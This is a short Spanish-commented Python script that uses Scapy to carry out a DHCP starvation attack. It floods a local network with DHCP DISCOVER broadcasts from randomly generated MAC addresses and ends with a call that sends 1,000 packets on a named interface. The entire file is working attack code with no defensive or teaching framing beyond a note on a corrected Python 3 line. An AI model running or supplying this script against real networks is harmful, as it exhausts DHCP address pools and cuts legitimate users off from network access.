# dhcp_starvation_corregido.py
from scapy.all import *
import random
import binascii

def generar_mac_aleatoria():
    return "02:00:00:%02x:%02x:%02x" % (
        random.randint(0, 255),
        random.randint(0, 255), 
        random.randint(0, 255)
    )

def ataque_dhcp(interfaz, cantidad=50):
    print(f"🚀 Iniciando ataque DHCP Starvation...")
    print(f"📡 Interfaz: {interfaz}")
    print(f"🎯 Paquetes a enviar: {cantidad}")
    
    for i in range(cantidad):
        mac = generar_mac_aleatoria()
        
        # *LÍNEA CORREGIDA* - Conversión correcta para Python 3
        mac_bytes = binascii.unhexlify(mac.replace(':', ''))
        
        # Construir paquete DHCP DISCOVER
        paquete_dhcp = (
            Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") /
            IP(src="0.0.0.0", dst="255.255.255.255") /
            UDP(sport=68, dport=67) /
            BOOTP(chaddr=mac_bytes) /  # *USAMOS mac_bytes en lugar del decode*
            DHCP(options=[("message-type", "discover"), "end"])
        )
        
        # Enviar paquete
        sendp(paquete_dhcp, iface=interfaz, verbose=0)
        
        if (i + 1) % 10 == 0:
            print(f"📦 Paquetes enviados: {i + 1}")
    
    print("✅ Ataque completado exitosamente")

# Ejemplo de uso
ataque_dhcp("Ethernet 2", 1000)  # Cambiar "eth0" por tu interfaz